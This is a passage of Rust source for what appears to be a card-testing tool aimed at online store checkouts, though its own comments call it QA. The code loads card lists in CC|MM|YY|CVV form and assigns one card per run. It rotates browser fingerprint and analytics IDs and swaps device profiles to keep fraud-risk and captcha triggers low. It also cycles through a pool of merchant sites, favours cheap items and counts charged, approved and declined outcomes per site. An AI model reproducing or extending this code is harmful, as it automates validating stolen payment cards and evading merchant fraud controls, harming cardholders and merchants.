    pub fn include_approximate_postal_code(include: bool, description: impl Into<String>) -> Self {
        Self {
            kind: VariantKind::Payload,
            description: description.into(),
            action: TinyChangeAction::SetIncludeApproximatePostalCode(include),
        }
    }

    pub fn marketing_consent_state(
        state: MarketingConsentState,
        description: impl Into<String>,
    ) -> Self {
        Self {
            kind: VariantKind::Payload,
            description: description.into(),
            action: TinyChangeAction::SetMarketingConsentState(state),
        }
    }

    pub fn credit_card_bin(include: bool, description: impl Into<String>) -> Self {
        Self {
            kind: VariantKind::Payload,
            description: description.into(),
            action: TinyChangeAction::SetCreditCardBin(include),
        }
    }

    /// Stable, secret-free identifier recorded in `active_conditions`.
    pub fn condition_key(&self) -> String {
        match &self.action {
            TinyChangeAction::DeviceProfile(profile) => {
                format!("header:device_profile={}", profile.id)
            }
            TinyChangeAction::RotateFingerprintId => {
                "fingerprint:rotate_fingerprint_id".to_string()
            }
            TinyChangeAction::RotateAnalyticsPageId => {
                "payload:rotate_analytics_page_id".to_string()
            }
            TinyChangeAction::SetIncludeApproximatePostalCode(value) => {
                format!("payload:include_approximate_postal_code={value}")
            }
            TinyChangeAction::SetMarketingConsentState(state) => {
                format!("payload:marketing_consent_state={}", state.as_str())
            }
            TinyChangeAction::SetCreditCardBin(value) => {
                format!("payload:include_credit_card_bin={value}")
            }
        }
    }

    pub fn kind(&self) -> VariantKind {
        self.kind
    }
}

/// Experiment variant: control baseline or one/more TinyChange conditions.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ExperimentVariant {
    pub id: String,
    pub kind: VariantKind,
    pub description: String,
    pub changes: Vec<TinyChange>,
}

impl ExperimentVariant {
    pub fn baseline() -> Self {
        Self {
            id: BASELINE_VARIANT_ID.to_string(),
            kind: VariantKind::Control,
            description:
                "Observed baseline: Chrome 159 / Windows / en-US generic + en-GB checkout GraphQL headers, unchanged payload"
                    .to_string(),
            changes: Vec::new(),
        }
    }

    pub fn new(
        id: impl Into<String>,
        kind: VariantKind,
        description: impl Into<String>,
        changes: Vec<TinyChange>,
    ) -> Self {
        Self {
            id: id.into(),
            kind,
            description: description.into(),
            changes,
        }
    }

    pub fn single_change(
        id: impl Into<String>,
        description: impl Into<String>,
        change: TinyChange,
    ) -> Self {
        let kind = change.kind;
        Self {
            id: id.into(),
            kind,
            description: description.into(),
            changes: vec![change],
        }
    }

    pub fn with_profile(
        id: impl Into<String>,
        description: impl Into<String>,
        profile: DeviceProfile,
    ) -> Self {
        let change =
            TinyChange::device_profile(profile.clone(), format!("device profile {}", profile.id));
        Self::single_change(id, description, change)
    }

    pub fn rotate_fingerprint_id(id: impl Into<String>, description: impl Into<String>) -> Self {
        Self::single_change(
            id,
            description,
            TinyChange::rotate_fingerprint_id("rotate _preventify_fingerprint_id per run"),
        )
    }

    pub fn rotate_analytics_page_id(id: impl Into<String>, description: impl Into<String>) -> Self {
        Self::single_change(
            id,
            description,
            TinyChange::rotate_analytics_page_id("rotate analytics.pageId per run"),
        )
    }

    pub fn include_approximate_postal_code(
        id: impl Into<String>,
        description: impl Into<String>,
        include: bool,
    ) -> Self {
        Self::single_change(
            id,
            description,
            TinyChange::include_approximate_postal_code(
                include,
                format!("includeApproximatePostalCode={include}"),
            ),
        )
    }

    pub fn marketing_consent_state(
        id: impl Into<String>,
        description: impl Into<String>,
        state: MarketingConsentState,
    ) -> Self {
        Self::single_change(
            id,
            description,
            TinyChange::marketing_consent_state(
                state,
                format!("marketingConsent[].consentState={}", state.as_str()),
            ),
        )
    }

    pub fn credit_card_bin(
        id: impl Into<String>,
        description: impl Into<String>,
        include: bool,
    ) -> Self {
        Self::single_change(
            id,
            description,
            TinyChange::credit_card_bin(
                include,
                format!("include payment.creditCardBin={include}"),
            ),
        )
    }

    pub fn condition_count(&self) -> usize {
        self.changes.len()
    }

    pub fn active_condition_keys(&self) -> Vec<String> {
        self.changes.iter().map(TinyChange::condition_key).collect()
    }

    pub fn is_overconditioned(&self) -> bool {
        self.changes.len() > MAX_RECOMMENDED_CONDITIONS
    }

    /// Structural validation + anti-overconditioning warnings.
    pub fn validate(&self) -> VariantValidation {
        let mut errors = Vec::new();
        let mut warnings = Vec::new();
        let condition_count = self.changes.len();
        let overconditioned = condition_count > MAX_RECOMMENDED_CONDITIONS;

        if self.id.trim().is_empty() {
            errors.push("variant id must not be empty".to_string());
        }
        if self.description.trim().is_empty() {
            errors.push("variant description must not be empty".to_string());
        }
        if condition_count > HARD_CONDITION_CAP {
            errors.push(format!(
                "variant stacks {condition_count} conditions, exceeding hard cap {HARD_CONDITION_CAP}"
            ));
        }
        if overconditioned {
            warnings.push(format!(
                "overconditioned: {condition_count} independent conditions stacked; max recommended is {MAX_RECOMMENDED_CONDITIONS} (too many conditions can increase risk/captcha)"
            ));
        }

        match self.kind {
            VariantKind::Control => {
                if condition_count != 0 {
                    errors.push("control variant must not declare changes".to_string());
                }
            }
            _ => {
                if condition_count == 0 {
                    errors.push(
                        "non-control variant must declare at least one condition".to_string(),
                    );
                }
            }
        }

        for (index, change) in self.changes.iter().enumerate() {
            if change.kind == VariantKind::Control {
                errors.push(format!("condition {index} must not have control kind"));
            }
            if change.description.trim().is_empty() {
                errors.push(format!("condition {index} description must not be empty"));
            }
            if let TinyChangeAction::DeviceProfile(profile) = &change.action {
                for error in profile.coherence_errors() {
                    errors.push(format!("condition {index} profile: {error}"));
                }
            }
            for previous in &self.changes[..index] {
                if previous == change {
                    errors.push(format!("duplicate condition at index {index}"));
                    break;
                }
            }
        }

        if condition_count == 1 {
            let change = &self.changes[0];
            let compatible = change.kind == self.kind
                || (self.kind == VariantKind::Fingerprint
                    && matches!(change.action, TinyChangeAction::DeviceProfile(_)));
            if !compatible {
                errors.push(format!(
                    "variant kind '{}' does not match single condition kind '{}'",
                    self.kind.as_str(),
                    change.kind.as_str()
                ));
            }
        } else if condition_count > 1 && self.kind == VariantKind::Control {
            errors.push("control variant must not declare changes".to_string());
        }

        VariantValidation {
            errors,
            warnings,
            condition_count,
            overconditioned,
        }
    }
}

/// Result of [`ExperimentVariant::validate`] / [`validate_variant`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct VariantValidation {
    pub errors: Vec<String>,
    pub warnings: Vec<String>,
    pub condition_count: usize,
    pub overconditioned: bool,
}

impl VariantValidation {
    pub fn is_valid(&self) -> bool {
        self.errors.is_empty()
    }

    pub fn is_overconditioned(&self) -> bool {
        self.overconditioned
    }
}

pub fn validate_variant(variant: &ExperimentVariant) -> VariantValidation {
    variant.validate()
}

fn experiment_mix64(mut z: u64) -> u64 {
    z = z.wrapping_add(0x9E37_79B9_7F4A_7C15);
    z = (z ^ (z >> 30)).wrapping_mul(0xBF58_476D_1CE4_E5B9);
    z = (z ^ (z >> 27)).wrapping_mul(0x94D0_49BB_1331_11EB);
    z ^ (z >> 31)
}

fn fnv1a64(bytes: &[u8]) -> u64 {
    let mut hash = 0xCBF2_9CE4_8422_2325u64;
    for byte in bytes {
        hash ^= *byte as u64;
        hash = hash.wrapping_mul(0x0000_0100_0000_01B3u64);
    }
    hash
}

/// Deterministic UUID-shaped value for per-run payload rotation. Same seed +
/// tag yields the same UUID; different run seeds yield different UUIDs.
pub fn make_run_uuid(seed: u64, tag: &str) -> String {
    let mut state = seed ^ fnv1a64(tag.as_bytes());
    let mut bytes = [0u8; 16];
    for chunk in bytes.chunks_mut(8) {
        state = experiment_mix64(state);
        let value = state.to_le_bytes();
        chunk.copy_from_slice(&value[..chunk.len()]);
    }
    bytes[6] = (bytes[6] & 0x0f) | 0x40;
    bytes[8] = (bytes[8] & 0x3f) | 0x80;
    format!(
        "{:02x}{:02x}{:02x}{:02x}-{:02x}{:02x}-{:02x}{:02x}-{:02x}{:02x}-{:02x}{:02x}{:02x}{:02x}{:02x}{:02x}",
        bytes[0],
        bytes[1],
        bytes[2],
        bytes[3],
        bytes[4],
        bytes[5],
        bytes[6],
        bytes[7],
        bytes[8],
        bytes[9],
        bytes[10],
        bytes[11],
        bytes[12],
        bytes[13],
        bytes[14],
        bytes[15]
    )
}

static EXPERIMENT_SEED_COUNTER: AtomicU64 = AtomicU64::new(0x517C_C1B7_2722_0A95);

/// Fresh entropy-ish seed for per-run payload rotation (not a secret).
pub fn next_experiment_run_seed() -> u64 {
    let nanos = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .map(|duration| duration.as_nanos() as u64)
        .unwrap_or(0);
    let counter = EXPERIMENT_SEED_COUNTER.fetch_add(0x9E37_79B9_7F4A_7C15, Ordering::Relaxed);
    nanos ^ counter.rotate_left(23) ^ ((std::process::id() as u64) << 32)
}

/// Apply a validated variant to a fresh context. Payload rotations use
/// `run_seed`; baseline leaves the context unchanged.
pub fn apply_variant_to_context(
    ctx: &mut FlowContext,
    variant: &ExperimentVariant,
    run_seed: u64,
) -> Result<VariantValidation> {
    let validation = variant.validate();
    if !validation.is_valid() {
        return Err(invalid_input_error(format!(
            "invalid variant '{}': {}",
            variant.id,
            validation.errors.join("; ")
        )));
    }
    for change in &variant.changes {
        match &change.action {
            TinyChangeAction::DeviceProfile(profile) => {
                ctx.apply_device_profile(profile.clone())?;
            }
            TinyChangeAction::RotateFingerprintId => {
                ctx.fingerprint_id = make_run_uuid(run_seed, "fingerprint");
            }
            TinyChangeAction::RotateAnalyticsPageId => {
                ctx.analytics_page_id = make_run_uuid(run_seed, "analytics_page");
            }
            TinyChangeAction::SetIncludeApproximatePostalCode(value) => {
                ctx.payload_options.include_approximate_postal_code = *value;
            }
            TinyChangeAction::SetMarketingConsentState(state) => {
                ctx.payload_options.marketing_consent_state = Some(*state);
            }
            TinyChangeAction::SetCreditCardBin(include) => {
                ctx.payload_options.include_credit_card_bin = *include;
            }
        }
    }
    Ok(validation)
}

// ---------------------------------------------------------------------------
// Card pool + redacted card secrets
// ---------------------------------------------------------------------------

/// Redacted card metadata safe for logs/records. Never contains PAN or CVV.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RedactedCard {
    pub bin: String,
    pub last4: String,
    pub fingerprint_hash: String,
    pub expiry_month: String,
    pub expiry_year: String,
}

impl fmt::Display for RedactedCard {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(
            f,
            "bin={} last4={} exp={}/{} fp={}",
            self.bin, self.last4, self.expiry_month, self.expiry_year, self.fingerprint_hash
        )
    }
}

/// Card secret with redacted Debug/Display. Raw fields are private and only
/// exposed through [`CardSecret::to_card_input`] for PCI tokenization.
#[derive(Clone, PartialEq, Eq)]
pub struct CardSecret {
    number: String,
    month: String,
    year: String,
    cvv: String,
}

impl CardSecret {
    /// Validate and store one card. Error messages never echo raw card data.
    pub fn new(
        number: impl Into<String>,
        month: impl Into<String>,
        year: impl Into<String>,
        cvv: impl Into<String>,
    ) -> Result<Self> {
        let number = number.into().trim().to_string();
        let month = month.into().trim().to_string();
        let year = year.into().trim().to_string();
        let cvv = cvv.into().trim().to_string();
        if !(12..=19).contains(&number.len()) || !number.bytes().all(|byte| byte.is_ascii_digit()) {
            return Err(invalid_input_error(
                "invalid card number shape (expected 12-19 digits)",
            ));
        }
        if month.len() != 2
            || !month.bytes().all(|byte| byte.is_ascii_digit())
            || !(1..=12).contains(&month.parse::<u32>().unwrap_or(0))
        {
            return Err(invalid_input_error(
                "invalid expiry month shape (expected 01-12)",
            ));
        }
        if year.len() != 2 || !year.bytes().all(|byte| byte.is_ascii_digit()) {
            return Err(invalid_input_error(
                "invalid expiry year shape (expected 2 digits)",
            ));
        }
        if !(3..=4).contains(&cvv.len()) || !cvv.bytes().all(|byte| byte.is_ascii_digit()) {
            return Err(invalid_input_error(
                "invalid CVV shape (expected 3-4 digits)",
            ));
        }
        Ok(Self {
            number,
            month,
            year,
            cvv,
        })
    }

    /// Parse `CC|MM|YY|CVV` (trimming whitespace/BOM).
    pub fn parse_line(line: &str) -> Result<Self> {
        let trimmed = line.trim().trim_start_matches('\u{feff}').trim();
        let parts: Vec<&str> = trimmed.split('|').collect();
        if parts.len() != 4 {
            return Err(invalid_input_error(
                "invalid card line shape (expected CC|MM|YY|CVV)",
            ));
        }
        Self::new(parts[0], parts[1], parts[2], parts[3])
    }

    pub fn bin(&self) -> &str {
        &self.number[..6]
    }

    pub fn last4(&self) -> &str {
        &self.number[self.number.len() - 4..]
    }

    pub fn expiry_month(&self) -> &str {
        &self.month
    }

    pub fn expiry_year(&self) -> &str {
        &self.year
    }

    pub fn luhn_valid(&self) -> bool {
        luhn_valid(&self.number)
    }

    /// Deterministic, non-reversible-for-logs card identifier (FNV-1a 64 over
    /// PAN|MM|YY|CVV; stable across processes/versions). Not a cryptographic
    /// KDF, only a correlation fingerprint for QA logs.
    pub fn fingerprint_hash(&self) -> String {
        let material = format!(
            "rust-sh-card-v1|{}|{}|{}|{}",
            self.number, self.month, self.year, self.cvv
        );
        format!("{:016x}", fnv1a64(material.as_bytes()))
    }

    pub fn redacted(&self) -> RedactedCard {
        RedactedCard {
            bin: self.bin().to_string(),
            last4: self.last4().to_string(),
            fingerprint_hash: self.fingerprint_hash(),
            expiry_month: self.month.clone(),
            expiry_year: self.year.clone(),
        }
    }

    /// Build the PCI `/sessions` card input. This is the only public way raw
    /// card fields leave the secret wrapper.
    pub fn to_card_input(&self, name: impl Into<String>) -> CardInput {
        CardInput {
            number: self.number.clone(),
            month: self.month.clone(),
            year: self.year.clone(),
            verification_value: self.cvv.clone(),
            name: name.into(),
        }
    }
}

impl fmt::Debug for CardSecret {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("CardSecret")
            .field("number", &"<redacted>")
            .field("cvv", &"<redacted>")
            .field("bin", &self.bin())
            .field("last4", &self.last4())
            .field("expiry", &format!("{}/{}", self.month, self.year))
            .field("fingerprint_hash", &self.fingerprint_hash())
            .finish()
    }
}

impl fmt::Display for CardSecret {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(
            f,
            "CardSecret(number=<redacted>, cvv=<redacted>, bin={}, last4={}, exp={}/{}, fp={})",
            self.bin(),
            self.last4(),
            self.month,
            self.year,
            self.fingerprint_hash()
        )
    }
}

/// Luhn check for a digit string (reported by [`CardPool`] but not required
/// to load, because QA/test card files may contain intentionally fake PANs).
pub fn luhn_valid(number: &str) -> bool {
    if !(12..=19).contains(&number.len()) || !number.bytes().all(|byte| byte.is_ascii_digit()) {
        return false;
    }
    let mut sum = 0u32;
    let mut double = false;
    for byte in number.bytes().rev() {
        let mut digit = (byte - b'0') as u32;
        if double {
            digit *= 2;
            if digit > 9 {
                digit -= 9;
            }
        }
        sum += digit;
        double = !double;
    }
    sum % 10 == 0
}

/// Safe load report for [`CardPool`] (no raw card data).
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct CardLoadReport {
    pub total_lines: usize,
    pub blank_lines: usize,
    pub valid_format: usize,
    pub invalid_shape: usize,
    pub luhn_failures: usize,
    pub duplicates_skipped: usize,
    pub loaded: usize,
}

/// Loaded card pool. Debug/Display only show counts, never card data.
#[derive(Clone, Default)]
pub struct CardPool {
    cards: Vec<CardSecret>,
    report: CardLoadReport,
}

impl fmt::Debug for CardPool {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("CardPool")
            .field("report", &self.report)
            .field("cards", &"<redacted>")
            .finish()
    }
}

impl fmt::Display for CardPool {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(
            f,
            "CardPool(loaded={}, invalid_shape={}, luhn_failures={}, duplicates_skipped={})",
            self.report.loaded,
            self.report.invalid_shape,
            self.report.luhn_failures,
            self.report.duplicates_skipped
        )
    }
}

impl CardPool {
    /// Load `CC|MM|YY|CVV` lines from a file. Invalid shapes are counted and
    /// skipped; Luhn failures are reported but do not reject cards.
    pub fn load_from_file<P: AsRef<Path>>(path: P) -> Result<Self> {
        let text = fs::read_to_string(path)?;
        Ok(Self::from_text(&text))
    }

    pub fn from_text(text: &str) -> Self {
        let mut cards = Vec::new();
        let mut report = CardLoadReport::default();
        let mut seen_fingerprints = HashSet::new();
        for line in text.lines() {
            report.total_lines += 1;
            let trimmed = line.trim().trim_start_matches('\u{feff}').trim();
            if trimmed.is_empty() {
                report.blank_lines += 1;
                continue;
            }
            let card = match CardSecret::parse_line(trimmed) {
                Ok(card) => card,
                Err(_) => {
                    report.invalid_shape += 1;
                    continue;
                }
            };
            report.valid_format += 1;
            if !card.luhn_valid() {
                report.luhn_failures += 1;
            }
            let fingerprint = card.fingerprint_hash();
            if seen_fingerprints.insert(fingerprint) {
                cards.push(card);
            } else {
                report.duplicates_skipped += 1;
            }
        }
        report.loaded = cards.len();
        Self { cards, report }
    }

    pub fn cards(&self) -> &[CardSecret] {
        &self.cards
    }

    pub fn report(&self) -> &CardLoadReport {
        &self.report
    }

    pub fn len(&self) -> usize {
        self.cards.len()
    }

    pub fn is_empty(&self) -> bool {
        self.cards.is_empty()
    }

    pub fn get(&self, index: usize) -> Option<&CardSecret> {
        self.cards.get(index)
    }

    /// Deterministic per-run card selection (one card per run index).
    pub fn card_for_run(&self, run_index: usize) -> Option<&CardSecret> {
        if self.cards.is_empty() {
            None
        } else {
            self.cards.get(run_index % self.cards.len())
        }
    }
}

// ---------------------------------------------------------------------------
// Synthetic address helper
// ---------------------------------------------------------------------------

pub const SYNTHETIC_QA_EMAIL: &str = "qa.tester@example.com";
pub const SYNTHETIC_QA_FIRST_NAME: &str = "QA";
pub const SYNTHETIC_QA_LAST_NAME: &str = "Tester";

/// Synthetic QA address record. Never use real customer PII here.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SyntheticAddress {
    pub address1: String,
    pub address2: String,
    pub city: String,
    pub province: String,
    pub postal_code: String,
    pub country: String,
    pub phone: String,
}

impl SyntheticAddress {
    /// Clearly synthetic UK QA values for GB/UK store flows. Phone uses the
    /// Ofcom reserved drama range (`07700 900123`) and email uses example.com.
    pub fn synthetic_uk_qa() -> Self {
        Self {
            address1: "1 QA Test Street".to_string(),
            address2: String::new(),
            city: "London".to_string(),
            province: "ENG".to_string(),
            postal_code: "SW1A 1AA".to_string(),
            country: "GB".to_string(),
            phone: "7700900123".to_string(),
        }
    }

    pub fn apply_to_context(&self, ctx: &mut FlowContext) {
        let country = self.country.to_ascii_uppercase();
        let (zone_code, currency) = match country.as_str() {
            "GB" | "UK" => (self.province.clone(), "GBP".to_string()),
            "US" => (self.province.clone(), "USD".to_string()),
            _ => (self.province.clone(), ctx.currency.clone()),
        };
        let country_code = if country == "UK" {
            "GB".to_string()
        } else {
            country.clone()
        };
        ctx.address1 = self.address1.clone();
        ctx.city = self.city.clone();
        ctx.postal_code = self.postal_code.clone();
        ctx.first_name = SYNTHETIC_QA_FIRST_NAME.to_string();
        ctx.last_name = SYNTHETIC_QA_LAST_NAME.to_string();
        ctx.zone_code = zone_code;
        ctx.country_code = country_code.clone();
        ctx.currency = currency;
        ctx.phone = self.phone.clone();
        ctx.phone_country_code = country_code;
        ctx.email = SYNTHETIC_QA_EMAIL.to_string();
    }
}

/// Loaded synthetic address pool (e.g. `addresses.json`).
#[derive(Debug, Clone, Default)]
pub struct AddressPool {
    addresses: Vec<SyntheticAddress>,
}

impl AddressPool {
    pub fn load_from_file<P: AsRef<Path>>(path: P) -> Result<Self> {
        let text = fs::read_to_string(path)?;
        Self::parse_json(&text)
    }

    pub fn parse_json(text: &str) -> Result<Self> {
        let value: Value = serde_json::from_str(text)?;
        let items = value
            .as_array()
            .ok_or_else(|| invalid_input_error("addresses JSON must be an array"))?;
        let mut addresses = Vec::new();
        for item in items {
            let address1 = item
                .get("address1")
                .and_then(Value::as_str)
                .unwrap_or("")
                .trim()
                .to_string();
            let city = item
                .get("city")
                .and_then(Value::as_str)
                .unwrap_or("")
                .trim()
                .to_string();
            let postal_code = item
                .get("zip")
                .and_then(Value::as_str)
                .unwrap_or("")
                .trim()
                .to_string();
            let country = item
                .get("country")
                .and_then(Value::as_str)
                .unwrap_or("")
                .trim()
                .to_string();
            let phone = item
                .get("phone")
                .and_then(Value::as_str)
                .unwrap_or("")
                .trim()
                .to_string();
            if address1.is_empty()
                || city.is_empty()
                || postal_code.is_empty()
                || country.is_empty()
            {
                continue;
            }
            addresses.push(SyntheticAddress {
                address1,
                address2: item
                    .get("address2")
                    .and_then(Value::as_str)
                    .unwrap_or("")
                    .trim()
                    .to_string(),
                city,
                province: item
                    .get("province")
                    .and_then(Value::as_str)
                    .unwrap_or("")
                    .trim()
                    .to_string(),
                postal_code,
                country,
                phone,
            });
        }
        Ok(Self { addresses })
    }

    pub fn addresses(&self) -> &[SyntheticAddress] {
        &self.addresses
    }

    pub fn len(&self) -> usize {
        self.addresses.len()
    }

    pub fn is_empty(&self) -> bool {
        self.addresses.is_empty()
    }

    pub fn get(&self, index: usize) -> Option<&SyntheticAddress> {
        self.addresses.get(index)
    }

    /// Apply a synthetic UK QA address to `ctx` (returns the applied record).
    pub fn apply_synthetic_uk_qa(ctx: &mut FlowContext) -> SyntheticAddress {
        let address = SyntheticAddress::synthetic_uk_qa();
        address.apply_to_context(ctx);
        address
    }

    pub fn apply_to_context(&self, index: usize, ctx: &mut FlowContext) -> Result<()> {
        if self.addresses.is_empty() {
            return Err(invalid_input_error("address pool is empty"));
        }
        let address = &self.addresses[index % self.addresses.len()];
        address.apply_to_context(ctx);
        Ok(())
    }
}

// ---------------------------------------------------------------------------
// Site pool (plain host list loader)
// ---------------------------------------------------------------------------

/// Safe load report for [`SitePool`].
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct SiteLoadReport {
    pub total_lines: usize,
    pub blank_lines: usize,
    pub comment_lines: usize,
    pub invalid_lines: usize,
    pub duplicates_skipped: usize,
    pub loaded: usize,
}

/// Loaded site pool from a plain host list (e.g. `sites.txt`). Entries are
/// normalized to `https://<host>` without credentials/path/query, deduped in
/// input order, and selected deterministically round-robin.
#[derive(Clone, Default, PartialEq, Eq)]
pub struct SitePool {
    sites: Vec<String>,
    report: SiteLoadReport,
    cursor: usize,
}

impl fmt::Debug for SitePool {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        f.debug_struct("SitePool")
            .field("loaded", &self.report.loaded)
            .field("cursor", &self.cursor)
            .field("report", &self.report)
            .finish()
    }
}

impl fmt::Display for SitePool {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(
            f,
            "SitePool(loaded={}, invalid={}, duplicates_skipped={}, cursor={})",
            self.report.loaded,
            self.report.invalid_lines,
            self.report.duplicates_skipped,
            self.cursor
        )
    }
}

fn normalize_site_entry(raw: &str) -> Option<String> {
    let trimmed = raw.trim().trim_start_matches('\u{feff}').trim();
    if trimmed.is_empty() {
        return None;
    }
    let candidate = if trimmed.contains("://") {
        let lower = trimmed.to_ascii_lowercase();
        if !lower.starts_with("https://") {
            return None;
        }
        trimmed.to_string()
    } else {
        if trimmed.contains(char::is_whitespace) || trimmed.contains('@') {
            return None;
        }
        format!("https://{trimmed}")
    };
    let url = Url::parse(&candidate).ok()?;
    if url.scheme() != "https" {
        return None;
    }
    if !url.username().is_empty() || url.password().is_some() {
        return None;
    }
    let host = url.host_str()?.trim().to_ascii_lowercase();
    if host.is_empty() {
        return None;
    }
    Some(match url.port() {
        Some(port) => format!("https://{host}:{port}"),
        None => format!("https://{host}"),
    })
}

impl SitePool {
    pub fn load_from_file<P: AsRef<Path>>(path: P) -> Result<Self> {
        let text = fs::read_to_string(path)?;
        Ok(Self::from_text(&text))
    }

    pub fn from_text(text: &str) -> Self {
        let mut sites = Vec::new();
        let mut report = SiteLoadReport::default();
        let mut seen = HashSet::new();
        for line in text.lines() {
            report.total_lines += 1;
            let trimmed = line.trim().trim_start_matches('\u{feff}').trim();
            if trimmed.is_empty() {
                report.blank_lines += 1;
                continue;
            }
            if trimmed.starts_with('#') {
                report.comment_lines += 1;
                continue;
            }
            let normalized = match normalize_site_entry(trimmed) {
                Some(site) => site,
                None => {
                    report.invalid_lines += 1;
                    continue;
                }
            };
            if seen.insert(normalized.clone()) {
                sites.push(normalized);
            } else {
                report.duplicates_skipped += 1;
            }
        }
        report.loaded = sites.len();
        Self {
            sites,
            report,
            cursor: 0,
        }
    }

    pub fn sites(&self) -> &[String] {
        &self.sites
    }

    pub fn report(&self) -> &SiteLoadReport {
        &self.report
    }

    pub fn len(&self) -> usize {
        self.sites.len()
    }

    pub fn is_empty(&self) -> bool {
        self.sites.is_empty()
    }

    pub fn cursor(&self) -> usize {
        self.cursor
    }

    pub fn reset_cursor(&mut self) {
        self.cursor = 0;
    }

    /// Deterministic round-robin lookup by run/site index (wraps modulo len).
    pub fn site_at(&self, index: usize) -> Option<&str> {
        if self.sites.is_empty() {
            None
        } else {
            self.sites.get(index % self.sites.len()).map(String::as_str)
        }
    }

    /// Return the current cursor site and advance round-robin.
    pub fn next_site(&mut self) -> Option<&str> {
        if self.sites.is_empty() {
            return None;
        }
        let index = self.cursor % self.sites.len();
        self.cursor = (index + 1) % self.sites.len();
        self.sites.get(index).map(String::as_str)
    }

    /// JSON summary containing only normalized sites and safe report counts.
    pub fn to_json(&self) -> Value {
        json!({
            "sites": self.sites,
            "cursor": self.cursor,
            "loaded": self.report.loaded,
            "invalid_lines": self.report.invalid_lines,
            "duplicates_skipped": self.report.duplicates_skipped,
        })
    }
}

// ---------------------------------------------------------------------------
// Go-parity site pool, health stats, deny-list, eviction and selection
// (port of sites.go + pool.go; additive to the legacy SitePool above)
// ---------------------------------------------------------------------------

/// Price used when a price string cannot be parsed (Go `sitePriceUnknown`).
pub const SITE_PRICE_UNKNOWN: f64 = 999999.0;
/// Sites priced at or below this value are dropped (Go `siteMinUsablePrice`).
pub const SITE_MIN_USABLE_PRICE: f64 = 0.01;
/// Price tier boundaries (Go `siteTierBudgetMax` / `siteTierMidMax`).
pub const SITE_TIER_BUDGET_MAX: f64 = 5.0;
pub const SITE_TIER_MID_MAX: f64 = 15.0;
/// Tier weights: budget 60%, mid 30%, high 10%.
pub const SITE_TIER_BUDGET_WEIGHT: f64 = 0.60;
pub const SITE_TIER_MID_WEIGHT: f64 = 0.30;
pub const SITE_TIER_HIGH_WEIGHT: f64 = 0.10;
/// Cumulative roll cut-offs used by the weighted pick.
pub const SITE_TIER_BUDGET_CUT: f64 = SITE_TIER_BUDGET_WEIGHT;
pub const SITE_TIER_MID_CUT: f64 = 0.90;
/// Health tracker tunables (Go `siteStats*`).
pub const SITE_STATS_MIN_SAMPLES: i64 = 8;
pub const SITE_STATS_DECLINE_CAP: f64 = 0.78;
pub const SITE_STATS_TTL_SECONDS: i64 = 86400;
/// Go `main.go` `maxRetries = 2` means 3 total attempts (initial + 2 retries).
pub const SITE_MAX_RETRIES: usize = 2;
pub const SITE_MAX_ATTEMPTS: usize = 3;

/// One entry of the Go-parity site pool (mirrors Go `SiteInfo`).
#[derive(Debug, Clone, PartialEq)]
pub struct SiteInfo {
    pub url: String,
    pub variant_id: String,
    pub price: f64,
    /// False when the price came from a plain URL list.
    pub price_known: bool,
}

impl fmt::Display for SiteInfo {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(
            f,
            "SiteInfo(url={}, variant_id={}, price={}, price_known={})",
            self.url,
            if self.variant_id.is_empty() {
                "-"
            } else {
                &self.variant_id
            },
            self.price,
            self.price_known
        )
    }
}

/// In-memory outcome counters of a single site (mirrors Go `SiteStat`).
#[derive(Debug, Clone, Copy, Default, PartialEq, Eq)]
pub struct SiteStat {
    pub charged: i64,
    pub approved: i64,
    pub declined: i64,
    pub errors: i64,
    /// Unix seconds of the last recorded outcome.
    pub last_ts: i64,
}

impl fmt::Display for SiteStat {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(
            f,
            "SiteStat(charged={}, approved={}, declined={}, errors={}, last_ts={})",
            self.charged, self.approved, self.declined, self.errors, self.last_ts
        )
    }
}

// ---------------------------------------------------------------------------
// URL helpers (Go siteNormalizeURL / siteURLMatches parity)
// ---------------------------------------------------------------------------

/// Normalises a site identifier: trims blanks, adds an `https://` scheme when
/// missing and strips trailing slashes (Go `siteNormalizeURL`). Paths/queries
/// are preserved, matching Go.
pub fn site_normalize_url(raw: &str) -> String {
    let trimmed = raw.trim();
    if trimmed.is_empty() {
        return String::new();
    }
    let mut url = trimmed.to_string();
    let lower = url.to_lowercase();
    if !lower.starts_with("http://") && !lower.starts_with("https://") {
        url = format!("https://{url}");
    }
    while url.ends_with('/') {
        let trimmed_url = &url[..url.len() - 1];
        if trimmed_url.is_empty() || trimmed_url.ends_with("://") {
            break;
        }
        url = trimmed_url.to_string();
    }
    url
}

/// Reports whether two site identifiers point at the same site (Go
/// `siteURLMatches`): raw trimmed equality wins, otherwise normalized equality.
pub fn site_url_matches(a: &str, b: &str) -> bool {
    let ta = a.trim();
    let tb = b.trim();
    if ta.is_empty() || tb.is_empty() {
        return false;
    }
    if ta == tb {
        return true;
    }
    site_normalize_url(ta) == site_normalize_url(tb)
}

// ---------------------------------------------------------------------------
// Price parsing (Go parsePriceFloat / siteParsePriceToken parity)
// ---------------------------------------------------------------------------

/// Applies the tolerant numeric rules to a single token (Go
/// `siteParsePriceToken`).
pub fn site_parse_price_token(tok: &str) -> Option<f64> {
    let mut num = String::new();
    let mut commas = 0usize;
    let mut dots = 0usize;
    for ch in tok.chars() {
        match ch {
            '0'..='9' => num.push(ch),
            ',' => {
                commas += 1;
                num.push(ch);
            }
            '.' => {
                dots += 1;
                num.push(ch);
            }
            _ => {}
        }
    }
    if num.is_empty() {
        return None;
    }
    if commas > 0 && dots == 1 {
        // thousands separator: 1,299.00 -> 1299.00
        num = num.replace(',', "");
    } else if commas > 0 && dots == 0 {
